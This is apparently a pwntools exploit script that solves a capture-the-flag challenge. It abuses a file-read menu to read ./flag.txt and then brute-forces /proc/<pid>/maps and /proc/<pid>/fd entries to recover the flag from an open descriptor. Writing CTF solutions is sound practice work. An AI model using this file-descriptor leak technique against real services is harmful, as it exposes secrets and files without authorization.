from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

global chall
chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def read_file(filename):
    sla(b'Choice: ', b'1')
    sla(b'Filename: ', filename)

def find_current_pid(start_id):
    for i in range(start_id + 1, 200):
        print(f"PID: {i}")
        read_file(f'/proc/{i}/maps'.encode())
        if b'chall' in chall.recvline():
            return i
        if b'chall' in chall.recvline():
            return i
    return 0

def find_flag():
    pid = find_current_pid(0)
    print(f"Found PID: {pid}")
    for i in range(3, 100):
        read_file(f'/proc/{pid}/fd/{i}'.encode())
        out = chall.recvuntil(b'1. Read file', drop=True)
        if b'File not found' not in out:
            print(f"fd {i}: {out.decode(errors='replace')}")
            return

def main():
    read_file(b'./flag.txt')
    find_flag()
    check()

if __name__ == "__main__":
    main()
